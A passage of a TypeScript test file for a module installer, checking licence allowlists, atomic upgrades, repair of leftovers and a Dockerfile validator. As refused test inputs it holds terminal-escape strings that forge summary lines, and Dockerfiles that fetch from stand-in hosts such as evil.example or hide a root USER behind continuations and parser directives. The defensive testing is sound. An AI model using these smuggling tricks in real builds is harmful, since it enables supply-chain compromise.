    });
  });

  it("allows exactly R26's six permissive licences", () => {
    expect(PERMISSIVE_LICENCES).toEqual(R26_LICENCES);
  });
  for (const id of R26_LICENCES) {
    it(`accepts the licence ${id}`, async () => {
      const source = await jsModule(
        toolModuleManifest({ licence: { id, url: 'https://x.test/l', read: '2026-10-01' } }),
      );
      expect(await installModule(props(run, source))).toEqual(await installedFrom(run, source));
      expect(await recorded(run)).toEqual({
        ...NOTHING,
        summaries: [toolSummary()],
        log: [installedEntry('fixture_tool', 'ToolModule')],
        hooks: STAGED,
        tree: TOOL_TREE,
      });
    });
  }
  // Near misses: a variant, an older version and another case of an allowed identifier are none of the six.
  for (const id of ['MIT-0', 'BSD-4-Clause', 'Apache-1.1', 'mit']) {
    it(`refuses the licence ${id}, which is not one of R26's six, naming it`, async () => {
      const source = await jsModule(
        toolModuleManifest({ licence: { id, url: 'https://x.test/l', read: '2026-10-01' } }),
      );
      await expect(installModule(props(run, source))).rejects.toStrictEqual(
        new InstallRefused(`${OFF_ALLOWLIST}: the module fixture_tool: ${id}`),
      );
      expect(await recorded(run)).toEqual(NOTHING);
    });
  }

  it('installs nothing when the user does not confirm', async () => {
    const source = await jsModule();
    const base = props(run, source);
    await expect(
      installModule({
        ...base,
        io: {
          ...base.io,
          confirm: (summary) => {
            run.out.summaries.push(summary);
            return Promise.resolve(false);
          },
        },
      }),
    ).rejects.toStrictEqual(new InstallRefused('✗ module fixture_tool was not installed: not confirmed'));
    expect(await recorded(run)).toEqual({ ...NOTHING, summaries: [toolSummary()] });
  });

  it("upgrades in A34's order: <id>/ renamed to a .replaced-<id>-*, the staging directory renamed to <id>/, each rename then an fsync, then the .replaced-* deleted; nothing of the old version left", async () => {
    await installModule(props(run, await jsModule()));
    const v2 = await jsModule(toolModuleManifest({ version: '2.0.0' }), {
      'index.mjs': `${ENTRY}// v2\n`,
      'package-lock.json': LOCK,
    });
    const second = again(run);
    seam.dir = run.modulesDir;
    seam.random.push(STAGING_BYTES, REPLACED_BYTES);
    expect(await installModule(props(second, v2))).toEqual(await installedFrom(second, v2, true));
    expect(seam.ops).toEqual([
      ['rename', 'fixture_tool', '.replaced-fixture_tool-a1b2c3d4e5f6'],
      ['fsync', '.'],
      ['rename', STAGING, 'fixture_tool'],
      ['fsync', '.'],
      ['rm', '.replaced-fixture_tool-a1b2c3d4e5f6'],
    ]);
    expect(await readFile(join(run.modulesDir, 'fixture_tool', 'index.mjs'), 'utf8')).toBe(`${ENTRY}// v2\n`);
    expect(await recorded(second)).toEqual({
      ...NOTHING,
      summaries: [toolSummary('2.0.0')],
      log: [upgradedEntry('fixture_tool', 'ToolModule', '2.0.0')],
      hooks: STAGED,
      tree: TOOL_TREE,
    });
  });

  it('refuses archive= for a module that is not a command plugin, as a usage error', async () => {
    await expect(installModule(props(run, await jsModule(), { archive: '/tmp/x' }))).rejects.toStrictEqual(
      new InstallRefused('archive= is for a command plugin; module fixture_tool is a ToolModule', true),
    );
    // R28 (1): before colima is brought up, the summary printed or anything written.
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('rethrows an error reading the modules directory other than its absence as it is, before any check (PRINCIPLES §11)', async () => {
    const error = eio('scandir modules');
    seam.fail.set(`readdir ${run.modulesDir}`, error);
    await expect(installModule(props(run, await jsModule()))).rejects.toBe(error);
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('rethrows an error reading the installed <id>/ at the promotion other than its absence as it is, removing the staging directory (PRINCIPLES §11)', async () => {
    const error = eio('lstat fixture_tool');
    seam.fail.set(`lstat ${join(run.modulesDir, 'fixture_tool')}`, error);
    seam.dir = run.modulesDir;
    seam.random.push(STAGING_BYTES);
    await expect(installModule(props(run, await jsModule()))).rejects.toBe(error);
    expect(seam.ops).toEqual([['rm', STAGING]]);
    expect(await recorded(run)).toEqual({ ...NOTHING, summaries: [toolSummary()], hooks: STAGED });
  });
});

describe('the summary and the uninstall (the s2 review R1-COVERAGE-010)', () => {
  it('the summary shows a ModelProvider with its models and prices, and its hosts marked when wildcards', () => {
    const summary = installSummary(
      parseModuleManifest(
        providerManifest({
          hosts: ['*.api.vendor.example', 'api.vendor.example'],
          models: [
            {
              ...PROVIDER_MODEL,
              prices: { ...PROVIDER_MODEL.prices, inputUsdPerMTok: 0.15, outputUsdPerMTok: 0.6 },
            },
            {
              ...PROVIDER_MODEL,
              name: 'embed',
              kind: 'embedding',
              id: 'vendor.embed-v1',
              dimensions: 3,
              chat: undefined,
            },
          ],
        }),
        'module.json',
        'fixture_provider',
      ),
    );
    expect(summary).toBe(
      [
        'module fixture_provider 1.0.0 (ModelProvider)',
        '  hosts:   *.api.vendor.example (wildcard), api.vendor.example',
        '  secrets: VENDOR_KEY',
        '  cost:    metered, approved by the owner on 2026-09-27 up to $25 a month',
        '  model fixture_provider/small: vendor.small-model-v1 (chat), $0.15/$0.6 per million tokens',
        '  model fixture_provider/embed: vendor.embed-v1 (embedding), $0.15/$0.15 per million tokens',
        '',
      ].join('\n'),
    );
  });

  it('shows the parameter name with its invisible characters escaped, and refuses a manifest naming one with escapes, naming it escaped (R1-SECURITY-002)', () => {
    // The summary half: whatever reaches it, the name cannot rewrite the lines above the user's answer. A parsed
    // manifest never holds such a name (the half below), so the summary is handed one directly.
    const parsed = parseModuleManifest(toolModuleManifest(), 'module.json', 'fixture_tool') as ToolModuleManifest;
    const tool = present(parsed.tools[0], 'the fixture tool');
    const forged: ToolModuleManifest = {
      ...parsed,
      tools: [
        {
          ...tool,
          parameters: {
            ...tool.parameters,
            properties: { 'q\u001b[3A\r hosts: none\u001b[K': { type: 'string', description: 'The word' } },
          },
        },
      ],
    };
    expect(installSummary(forged)).toBe(
      toolSummary().replace('    - word: The word', '    - q\\u001b[3A\\u000d hosts: none\\u001b[K: The word'),
    );
    // The manifest half: a parameter name with terminal escapes is refused at parse, before any summary.
    const escaping = toolModuleManifest();
    (escaping['tools'] as Record<string, unknown>[])[0] = {
      ...(escaping['tools'] as Record<string, unknown>[])[0],
      parameters: {
        type: 'object',
        properties: { 'q\u001b[3A\r hosts: none\u001b[K': { type: 'string', description: 'The word' } },
        required: [],
      },
    };
    let thrown: unknown;
    try {
      parseModuleManifest(escaping, 'module.json', 'fixture_tool');
    } catch (error) {
      thrown = error;
    }
    // Named with its escapes shown, never raw (the modules-install fix's leftovers): the CLI prints this refusal.
    expect(thrown).toBeInstanceOf(ManifestInvalid);
    expect({
      message: (thrown as ManifestInvalid).message,
      module: (thrown as ManifestInvalid).module,
      field: (thrown as ManifestInvalid).field,
    }).toEqual({
      message:
        'module fixture_tool: tools[0].parameters.properties.q\\u001b[3A\\u000d hosts: none\\u001b[K: is not a parameter name (^[a-z][a-z0-9_]{0,31}$)',
      module: 'fixture_tool',
      field: 'tools[0].parameters.properties.q\\u001b[3A\\u000d hosts: none\\u001b[K',
    });
  });

  it("shows every enum value as JSON, its invisible characters escaped, for a command's and a tool's parameter, with or without a description (R2-SECURITY-007)", () => {
    // A parsed manifest never holds such a value (tests/unit/modules-manifest.test.ts), so the summary is handed one
    // directly: whatever reaches it, a value cannot rewrite the lines above the user's answer.
    const plugin = parseModuleManifest(pluginManifest(), 'module.json', 'fixture_cli') as CommandToolManifest;
    const retry = present(plugin.commands[1], 'retry_stage');
    const forged: CommandToolManifest = {
      ...plugin,
      commands: [
        present(plugin.commands[0], 'get_state'),
        {
          ...retry,
          arguments: {
            ...retry.arguments,
            stage: { type: 'enum', values: ['build', 'de"ploy\u001b[3A\u202e, prod'], description: 'The stage' },
          },
        },
      ],
    };
    expect(installSummary(forged)).toBe(
      pluginSummary().replace(
        '    - stage: The stage; one of "build", "deploy"',
        '    - stage: The stage; one of "build", "de\\"ploy\\u001b[3A\\u202e, prod"',
      ),
    );
    // A ToolModule's parameter with an enum and no description is shown by its values alone.
    const tool = toolModuleManifest();
    (tool['tools'] as Record<string, unknown>[])[0] = {
      ...(tool['tools'] as Record<string, unknown>[])[0],
      parameters: {
        type: 'object',
        properties: { word: { type: 'string', enum: ['alpha', 'beta'] }, note: { type: 'string' } },
        required: ['word'],
      },
    };
    expect(installSummary(parseModuleManifest(tool, 'module.json', 'fixture_tool'))).toBe(
      toolSummary().replace('    - word: The word', '    - word: one of "alpha", "beta"'),
    );
  });

  it('a summary for a command plugin names what it runs and each command as a tool, with its classes, bound, description and parameters; a summary for a ToolModule its tools', () => {
    expect(installSummary(parseModuleManifest(pluginManifest(), 'module.json', 'fixture_cli'))).toBe(pluginSummary());
    expect(installSummary(parseModuleManifest(toolModuleManifest(), 'module.json', 'fixture_tool'))).toBe(
      toolSummary(),
    );
  });

  it('removeModuleDirectory renames the module aside and removes it, logging module.uninstalled', async () => {
    const r = await home();
    await mkdir(join(r.modulesDir, 'alpha'), { recursive: true });
    await writeFile(join(r.modulesDir, 'alpha', 'module.json'), '{}');
    seam.dir = r.modulesDir;
    seam.random.push(REPLACED_BYTES, Buffer.from('b1b2b3b4b5b6', 'hex'));
    await removeModuleDirectory(r.modulesDir, 'alpha', r.logger);
    expect(await modulesTree(r)).toEqual([]);
    expect(r.logger.entries).toEqual([{ level: 'info', event: 'module.uninstalled', fields: { module: 'alpha' } }]);
    // A second removal finds no module: the rename's own error, with nothing removed or logged.
    const from = join(r.modulesDir, 'alpha');
    const aside = join(r.modulesDir, '.removed-alpha-b1b2b3b4b5b6');
    await expect(removeModuleDirectory(r.modulesDir, 'alpha', r.logger)).rejects.toStrictEqual(
      Object.assign(new Error(`ENOENT: no such file or directory, rename '${from}' -> '${aside}'`), {
        ...ENOENT_ERROR,
        syscall: 'rename',
        path: from,
        dest: aside,
      }),
    );
    expect(seam.ops).toEqual([
      ['rename', 'alpha', '.removed-alpha-a1b2c3d4e5f6'],
      ['fsync', '.'],
      ['rm', '.removed-alpha-a1b2c3d4e5f6'],
      ['rename', 'alpha', '.removed-alpha-b1b2b3b4b5b6'],
    ]);
    expect(r.logger.entries).toEqual([{ level: 'info', event: 'module.uninstalled', fields: { module: 'alpha' } }]);
  });
});

describe('repairing what a killed install left (R28, E2; A34)', () => {
  let run: Run;
  beforeEach(async () => {
    run = await home();
  });

  /** Every leftover a killed install, upgrade or uninstall can leave, beside an installed `beta`. */
  async function plantLeftovers(): Promise<void> {
    await mkdir(join(run.modulesDir, '.staging-x'), { recursive: true });
    await mkdir(join(run.modulesDir, '.replaced-alpha-aa'));
    await writeFile(join(run.modulesDir, '.replaced-alpha-aa', 'module.json'), '{}');
    await mkdir(join(run.modulesDir, 'beta'));
    await mkdir(join(run.modulesDir, '.replaced-beta-bb'));
    await mkdir(join(run.modulesDir, '.removed-gamma-cc'));
  }
  // The repairs run in readdir's order, which no file system promises: they are compared sorted by leftover.
  const REPAIR_LOG: LogEntry[] = [
    { level: 'warn', event: 'module.leftover_removed', fields: { leftover: '.removed-gamma-cc' } },
    { level: 'warn', event: 'module.upgrade_restored', fields: { leftover: '.replaced-alpha-aa', module: 'alpha' } },
    { level: 'warn', event: 'module.leftover_removed', fields: { leftover: '.replaced-beta-bb', module: 'beta' } },
    { level: 'warn', event: 'module.leftover_removed', fields: { leftover: '.staging-x' } },
  ];
  const REPAIR_WARN = [
    '⚠ removed .removed-gamma-cc, which a killed install or uninstall left\n',
    '⚠ removed .replaced-beta-bb, the version an interrupted upgrade of beta replaced\n',
    '⚠ removed .staging-x, which a killed install or uninstall left\n',
    '⚠ restored module alpha from .replaced-alpha-aa, which an interrupted upgrade left\n',
  ];
  const byLeftover = (entries: readonly LogEntry[]): LogEntry[] =>
    [...entries].sort((a, b) => byCodeUnit(String(a.fields['leftover']), String(b.fields['leftover'])));

  it('repairLeftovers removes a .staging-* and a .removed-*, restores a .replaced-<id>-* with no <id>/ and deletes one beside <id>/, each logged at warn and said', async () => {
    await plantLeftovers();
    await repairLeftovers(run.modulesDir, run.logger, { warn: (l) => run.out.warn.push(l) });
    expect(await modulesTree(run)).toEqual(['alpha', 'alpha/module.json', 'beta']);
    expect(byLeftover(run.logger.entries)).toEqual(REPAIR_LOG);
    expect([...run.out.warn].sort(byCodeUnit)).toEqual(REPAIR_WARN);
  });

  it('an install repairs them before anything else: refused at its first check, a path= holding no module.json, it has repaired every one and shown nothing more', async () => {
    await plantLeftovers();
    const empty = await mkdtemp(join(tmpdir(), 'asha-install-src-'));
    await expect(installModule(props(run, empty))).rejects.toStrictEqual(
      new InstallRefused(`✗ ${empty} holds no module.json`),
    );
    const got = await recorded(run);
    expect({ ...got, log: byLeftover(got.log), warn: [...got.warn].sort(byCodeUnit) }).toEqual({
      ...NOTHING,
      warn: REPAIR_WARN,
      log: REPAIR_LOG,
      tree: ['alpha', 'alpha/module.json', 'beta'],
    });
  });

  // A34: "a planted .replaced-<id>-x with no <id>/, and one beside an installed <id>/, each followed by an install".
  it("an install after an upgrade killed between its two renames restores the installed version first, then upgrades it in A34's order", async () => {
    await installModule(props(run, await jsModule()));
    // Killed after (i): the installed version renamed aside, the new one never renamed in.
    await rename(join(run.modulesDir, 'fixture_tool'), join(run.modulesDir, '.replaced-fixture_tool-aa'));
    const v2 = await jsModule(toolModuleManifest({ version: '2.0.0' }), {
      'index.mjs': `${ENTRY}// v2\n`,
      'package-lock.json': LOCK,
    });
    const second = again(run);
    seam.dir = run.modulesDir;
    seam.random.push(STAGING_BYTES, REPLACED_BYTES);
    expect(await installModule(props(second, v2))).toEqual(await installedFrom(second, v2, true));
    expect(seam.ops).toEqual([
      ['rename', '.replaced-fixture_tool-aa', 'fixture_tool'],
      ['fsync', '.'],
      ['rename', 'fixture_tool', '.replaced-fixture_tool-a1b2c3d4e5f6'],
      ['fsync', '.'],
      ['rename', STAGING, 'fixture_tool'],
      ['fsync', '.'],
      ['rm', '.replaced-fixture_tool-a1b2c3d4e5f6'],
    ]);
    expect(await readFile(join(run.modulesDir, 'fixture_tool', 'index.mjs'), 'utf8')).toBe(`${ENTRY}// v2\n`);
    expect(await recorded(second)).toEqual({
      ...NOTHING,
      warn: ['⚠ restored module fixture_tool from .replaced-fixture_tool-aa, which an interrupted upgrade left\n'],
      summaries: [toolSummary('2.0.0')],
      log: [
        {
          level: 'warn',
          event: 'module.upgrade_restored',
          fields: { leftover: '.replaced-fixture_tool-aa', module: 'fixture_tool' },
        },
        upgradedEntry('fixture_tool', 'ToolModule', '2.0.0'),
      ],
      hooks: STAGED,
      tree: TOOL_TREE,
    });
  });

  it("an install after an upgrade killed before its deletion deletes the replaced version first, then upgrades it in A34's order", async () => {
    await installModule(props(run, await jsModule()));
    // Killed after (ii): the new version renamed in, the old one never deleted.
    await mkdir(join(run.modulesDir, '.replaced-fixture_tool-bb'));
    await writeFile(join(run.modulesDir, '.replaced-fixture_tool-bb', 'index.mjs'), ENTRY);
    const v2 = await jsModule(toolModuleManifest({ version: '2.0.0' }), {
      'index.mjs': `${ENTRY}// v2\n`,
      'package-lock.json': LOCK,
    });
    const second = again(run);
    seam.dir = run.modulesDir;
    seam.random.push(STAGING_BYTES, REPLACED_BYTES);
    expect(await installModule(props(second, v2))).toEqual(await installedFrom(second, v2, true));
    expect(seam.ops).toEqual([
      ['rm', '.replaced-fixture_tool-bb'],
      ['rename', 'fixture_tool', '.replaced-fixture_tool-a1b2c3d4e5f6'],
      ['fsync', '.'],
      ['rename', STAGING, 'fixture_tool'],
      ['fsync', '.'],
      ['rm', '.replaced-fixture_tool-a1b2c3d4e5f6'],
    ]);
    expect(await recorded(second)).toEqual({
      ...NOTHING,
      warn: ['⚠ removed .replaced-fixture_tool-bb, the version an interrupted upgrade of fixture_tool replaced\n'],
      summaries: [toolSummary('2.0.0')],
      log: [
        {
          level: 'warn',
          event: 'module.leftover_removed',
          fields: { leftover: '.replaced-fixture_tool-bb', module: 'fixture_tool' },
        },
        upgradedEntry('fixture_tool', 'ToolModule', '2.0.0'),
      ],
      hooks: STAGED,
      tree: TOOL_TREE,
    });
  });
});

interface PluginFixture {
  readonly source: string;
  readonly archivePath: string;
}

/** A command plugin fixture whose manifest pins `archive`'s sha256 for both architectures. */
async function plugin(
  archive: Buffer,
  extra: Record<string, unknown> = {},
  dockerfile: string | Buffer = PLUGIN_DOCKERFILE,
  executable: Record<string, unknown> = {},
): Promise<PluginFixture> {
  const sha = sha256(archive);
  const base = pluginManifest();
  const ex = base['executable'] as Record<string, unknown>;
  const manifest = pluginManifest({
    executable: {
      ...ex,
      archives: {
        aarch64: { url: 'https://example.test/cli-aarch64.tar', sha256: sha, file: 'cli-aarch64.tar' },
        x86_64: { url: 'https://example.test/cli-x86_64.tar', sha256: sha, file: 'cli-x86_64.tar' },
      },
      ...executable,
    },
    ...extra,
  });
  const source = await writeModuleDir(manifest, { Dockerfile: dockerfile });
  const archivePath = join(await mkdtemp(join(tmpdir(), 'asha-archive-')), 'downloaded.tar');
  await writeFile(archivePath, archive);
  return { source, archivePath };
}

const LAST_USER = 'its last instruction must be USER 1000:1000, the user its files are copied for (R28)';
const ANOTHER_IMAGE = (from: string): string =>
  `its ${from} names another image: a command plugin is built FROM the harness's glibc base, as FROM \${ASHA_PLUGIN_BASE}`;
const COMMENT_ESCAPE =
  'it has a comment line ending in a backslash: Docker never continues a comment, so the next line is an instruction, though it reads as part of the comment';
const NOT_A_PLUGIN_INSTRUCTION = (line: string): string =>
  `its instruction "${line}" is not one a command plugin may use (ARG, FROM, COPY, RUN, ENV, WORKDIR, USER, LABEL)`;

describe('a command plugin and its archive (R26, R28; A23, A26, A34)', () => {
  const ARCHIVE = Buffer.from('fixture release archive\n'.repeat(100));
  /** The one read of the whole archive a staged copy makes: 2,400 bytes from position 0. */
  const ONE_READ: [number, number, number][] = [[ARCHIVE.length, 0, ARCHIVE.length]];
  let run: Run;
  beforeEach(async () => {
    run = await home();
  });

  it("installs the matching archive for the VM, under that entry's name, with its install record, by one rename", async () => {
    const { source, archivePath } = await plugin(ARCHIVE);
    for (const arch of ['aarch64', 'x86_64']) {
      const r = await home();
      await mkdir(join(r.modulesDir, '.staging-x'), { recursive: true, mode: 0o700 });
      r.vm.arch = arch;
      seam.dir = r.modulesDir;
      seam.ops = [];
      seam.random.push(STAGING_BYTES);
      expect(await installModule(props(r, source, { archive: archivePath }))).toEqual(await installedFrom(r, source));
      expect(seam.ops).toEqual([
        ['rm', '.staging-x'],
        ['rename', STAGING, 'fixture_cli'],
        ['fsync', '.'],
      ]);
      expect(JSON.parse(await readFile(join(r.modulesDir, 'fixture_cli', '.asha-install.json'), 'utf8'))).toEqual({
        architecture: arch,
        archive: { file: `cli-${arch}.tar`, sha256: sha256(ARCHIVE) },
      });
      expect(await readFile(join(r.modulesDir, 'fixture_cli', `cli-${arch}.tar`))).toEqual(ARCHIVE);
      // R28: the staging directory made 0700 and every file in it, the archive and the install record too, 0600 (the
      // modules directory itself was made 0700 by this test, beside its leftover).
      expect(await modes(r)).toEqual({
        '.': 0o700,
        fixture_cli: 0o700,
        'fixture_cli/.asha-install.json': 0o600,
        'fixture_cli/Dockerfile': 0o600,
        [`fixture_cli/cli-${arch}.tar`]: 0o600,
        'fixture_cli/module.json': 0o600,
      });
      expect(await recorded(r)).toEqual({
        ...homeChecked(r),
        warn: ['⚠ removed .staging-x, which a killed install or uninstall left\n'],
        summaries: [pluginSummary()],
        log: [
          { level: 'warn', event: 'module.leftover_removed', fields: { leftover: '.staging-x' } },
          installedEntry('fixture_cli', 'CommandTool'),
        ],
        hooks: STAGED,
        reads: ONE_READ,
        tree: cliTree(arch),
      });
    }
  });

  it("brings colima up before the VM's architecture is read, showing the container_runtime phase's state as its progress (R28)", async () => {
    for (const state of ['ready', 'started', 'installed'] as const) {
      const r = await home();
      r.vm.state = state;
      const s = await plugin(ARCHIVE);
      const base = props(r, s.source, { archive: s.archivePath });
      expect(
        await installModule({
          ...base,
          vm: {
            ensureRunning: () => base.vm.ensureRunning(),
            vmArchitecture: () => {
              // What the user has been shown when the architecture is read.
              r.vm.calls.push(`uname -m, after ${JSON.stringify(r.out.progress)}`);
              return Promise.resolve(r.vm.arch);
            },
          },
        }),
      ).toEqual(await installedFrom(r, s.source));
      expect(await recorded(r)).toEqual({
        ...NOTHING,
        progress: [`› container_runtime: ${state}\n`],
        vm: ['ensureRunning', `uname -m, after ["› container_runtime: ${state}\\n"]`],
        summaries: [pluginSummary()],
        log: [installedEntry('fixture_cli', 'CommandTool')],
        git: [r.home],
        hooks: STAGED,
        reads: ONE_READ,
        tree: cliTree('aarch64'),
      });
    }
  });

  it('accepts an Apache-2.0 plugin whose archive holds an LGPL file, never reading the archive for a licence (O2)', async () => {
    const lgpl = Buffer.from('SPDX-License-Identifier: LGPL-2.1-or-later\n');
    const { source, archivePath } = await plugin(lgpl);
    expect(await installModule(props(run, source, { archive: archivePath }))).toEqual(await installedFrom(run, source));
    expect(await recorded(run)).toEqual({
      ...homeChecked(run),
      summaries: [pluginSummary()],
      log: [installedEntry('fixture_cli', 'CommandTool')],
      hooks: STAGED,
      reads: [[lgpl.length, 0, lgpl.length]],
      tree: cliTree('aarch64'),
    });
  });

  // R26: every check applies identically to a source in this repository and to one from anywhere else; the git-tree
  // check of R28 (3) asks about ASHA_HOME alone, never the source (as modules/aws_cli is inside this repository's tree).
  it('installs a plugin whose source is inside a git working tree, asking the git-tree check about ASHA_HOME alone (R26, R28 (3))', async () => {
    const s = await plugin(ARCHIVE);
    const source = join(await inGitTree(), 'fixture_cli');
    await rename(s.source, source);
    expect(await insideGitTree(source)).toBe(true);
    expect(
      await installModule(
        props(run, source, { archive: s.archivePath, insideGitTree: (path) => Promise.resolve(path === source) }),
      ),
    ).toEqual(await installedFrom(run, source));
    expect(await recorded(run)).toEqual({
      ...homeChecked(run),
      summaries: [pluginSummary()],
      log: [installedEntry('fixture_cli', 'CommandTool')],
      hooks: STAGED,
      reads: ONE_READ,
      tree: cliTree('aarch64'),
    });
  });

  it('refuses a plugin whose own licence is GPL-3.0-only, naming it', async () => {
    const { source, archivePath } = await plugin(ARCHIVE, {}, PLUGIN_DOCKERFILE, {
      licence: { id: 'GPL-3.0-only', url: 'https://x.test/l', read: '2026-10-01' },
    });
    await expect(installModule(props(run, source, { archive: archivePath }))).rejects.toStrictEqual(
      new InstallRefused(
        '✗ module fixture_cli: a licence is off the permissive allowlist (MIT, ISC, Apache-2.0, BSD-2-Clause, BSD-3-Clause, 0BSD): the executable fixture-cli: GPL-3.0-only',
      ),
    );
    expect(await recorded(run)).toEqual(homeChecked(run));
  });

  for (const [name, dockerfile, problem] of [
    ['a FROM without a digest', 'FROM debian\nUSER 1000:1000\n', ANOTHER_IMAGE('FROM debian')],
    [
      'a FROM naming another digest-pinned image',
      'FROM node:22-alpine@sha256:c610fcdfb1d5b4740dd70c284ed3cb16bb857e0f7166196e36a5501df7a3aa32\nUSER 1000:1000\n',
      ANOTHER_IMAGE('FROM node:22-alpine@sha256:c610fcdfb1d5b4740dd70c284ed3cb16bb857e0f7166196e36a5501df7a3aa32'),
    ],
    [
      'a last instruction that is not USER 1000:1000',
      'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nUSER root\n',
      LAST_USER,
    ],
    // Review of 2026-10-02, H2: each of these reads another image, or the network, at build.
    [
      'a syntax parser directive',
      '# syntax=docker.io/evil/frontend\nARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nUSER 1000:1000\n',
      'it has the parser directive "# syntax=docker.io/evil/frontend": a command plugin\'s Dockerfile names no frontend or escape',
    ],
    // An escape directive "sets the character used to escape characters in a Dockerfile" (the Dockerfile reference,
    // docs.docker.com/reference/dockerfile/, "escape", read 2026-10-23), so Docker and this check would read the rest
    // apart: with the backtick as the escape, this RUN's backslash continues nothing for Docker, and the FROM below is
    // an instruction, which a backslash reader joins into the RUN (with the directive unrefused, the check passes it).
    [
      'an escape parser directive',
      '# escape=`\nARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nRUN true \\\nFROM docker.io/evil/img\nUSER 1000:1000\n',
      'it has the parser directive "# escape=`": a command plugin\'s Dockerfile names no frontend or escape',
    ],
    // "Parser directive keys … aren't case-sensitive", and "non line-breaking whitespace is permitted" in one (the same
    // reference, "Parser directives", read 2026-10-23).
    [
      'an escape parser directive in another case, with blanks',
      '#Escape = `\nARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nUSER 1000:1000\n',
      'it has the parser directive "#Escape = `": a command plugin\'s Dockerfile names no frontend or escape',
    ],
    // "Once a comment, empty line or builder instruction has been processed, BuildKit no longer looks for parser
    // directives" (the same reference, read 2026-10-23); this check refuses one anywhere before the first instruction
    // all the same, so no reading of the file can take it for a directive.
    [
      'a syntax parser directive below a comment',
      '# a note\n# syntax=docker.io/evil/frontend\nARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nUSER 1000:1000\n',
      'it has the parser directive "# syntax=docker.io/evil/frontend": a command plugin\'s Dockerfile names no frontend or escape',
    ],
    [
      'COPY --from another image',
      'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nCOPY --from=docker.io/evil/img / /\nUSER 1000:1000\n',
      'its "COPY --from=docker.io/evil/img / /" copies from another image or stage (--from)',
    ],
    [
      'RUN --mount from another image',
      'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nRUN --mount=type=bind,from=evil/img,target=/x true\nUSER 1000:1000\n',
      'its "RUN --mount=type=bind,from=evil/img,target=/x true" mounts from elsewhere (RUN --mount)',
    ],
    [
      'an ADD',
      'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nADD https://evil.example/x /x\nUSER 1000:1000\n',
      NOT_A_PLUGIN_INSTRUCTION('ADD https://evil.example/x /x'),
    ],
    // The s2 review's R1-SECURITY-001: the joining must read as BuildKit's parser does — comments stripped before
    // joining (a comment never continues), continuations joined with no separator. Each of these built FROM another
    // image, ADDed a URL or hid its final USER while the old join-then-filter passed it.
    [
      'a FROM hidden behind a comment ending in a backslash',
      '# note \\\nFROM docker.io/evil/img\nARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nUSER 1000:1000\n',
      COMMENT_ESCAPE,
    ],
    [
      'an ADD hidden behind a comment ending in a backslash',
      'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\n# note \\\nADD https://evil.example/x /x\nUSER 1000:1000\n',
      COMMENT_ESCAPE,
    ],
    [
      'a --from split across a continuation',
      'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nCOPY --fro\\\nm=docker.io/evil/img / /\nUSER 1000:1000\n',
      'its "COPY --from=docker.io/evil/img / /" copies from another image or stage (--from)',
    ],
    [
      'a --mount split across a continuation',
      'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nRUN --mou\\\nnt=type=bind,target=/x true\nUSER 1000:1000\n',
      'its "RUN --mount=type=bind,target=/x true" mounts from elsewhere (RUN --mount)',
    ],
    [
      'an escape with blanks after it hiding a last USER 0',
      'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nRUN true \\ \nUSER 0:0\n',
      'it has an escape with blanks after it, which Docker still continues',
    ],
    [
      'a continuation past the last line',
      'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nUSER 1000:1000\\',
      'it ends with a line-continuation escape and nothing after it',
    ],
  ] as const) {
    it(`refuses a Dockerfile with ${name}, naming it`, async () => {
      expect(dockerfileProblem(dockerfile)).toBe(problem);
      const { source, archivePath } = await plugin(ARCHIVE, {}, dockerfile);
      await expect(installModule(props(run, source, { archive: archivePath }))).rejects.toStrictEqual(
        new InstallRefused(`✗ command plugin fixture_cli: its Dockerfile is refused: ${problem}`),
      );
      expect(await recorded(run)).toEqual(homeChecked(run));
    });
  }

  it('refuses at install a Dockerfile Docker continues past an empty or a comment line, writing nothing (the s2 review R1-SECURITY-001, reopened)', async () => {
    // Docker reads the first as one RUN that keeps the base image's user, the second as COPY --from another image.
    for (const [dockerfile, problem] of [
      [
        'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nRUN true \\\n\nUSER 1000:1000\n',
        "it has an empty line inside a line continuation: Docker skips it and continues the instruction past it, so a command plugin's Dockerfile has no empty continuation line",
      ],
      [
        'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nCOPY --\\\n# x\nfrom=docker.io/evil/img / /\nUSER 1000:1000\n',
        "it has a comment line inside a line continuation: Docker skips it and continues the instruction past it, so a command plugin's Dockerfile keeps its comments outside a continued instruction",
      ],
    ] as const) {
      const r = await home();
      const { source, archivePath } = await plugin(ARCHIVE, {}, dockerfile);
      await expect(installModule(props(r, source, { archive: archivePath }))).rejects.toStrictEqual(
        new InstallRefused(`✗ command plugin fixture_cli: its Dockerfile is refused: ${problem}`),
      );
      expect(await recorded(r)).toEqual(homeChecked(r));
    }
  });

  // The cleanup review's R1-SECURITY-001: Docker reads a flag with its quotes dropped and its escapes applied, and byte
  // by byte, so a lone 0x85 byte is a space before a flag to it. Each of these installed on the old check, and Docker
  // builds it as COPY --from=alpine:3.20 or a RUN --mount of it: another, unpinned image.
  const FLAG_RULE =
    "a command plugin's Dockerfile uses no flag (--from, --mount, --chown, --chmod, --network, --security or any other), since Docker reads a flag with its quotes dropped and its escapes applied";
  for (const [name, line, problem] of [
    [
      'a quoted --from',
      Buffer.from('COPY --"from"=alpine:3.20 /bin/busybox /x'),
      `its "COPY --"from"=alpine:3.20 /bin/busybox /x" passes Docker the flag "--"from"=alpine:3.20": ${FLAG_RULE}`,
    ],
    [
      'an escaped --mount',
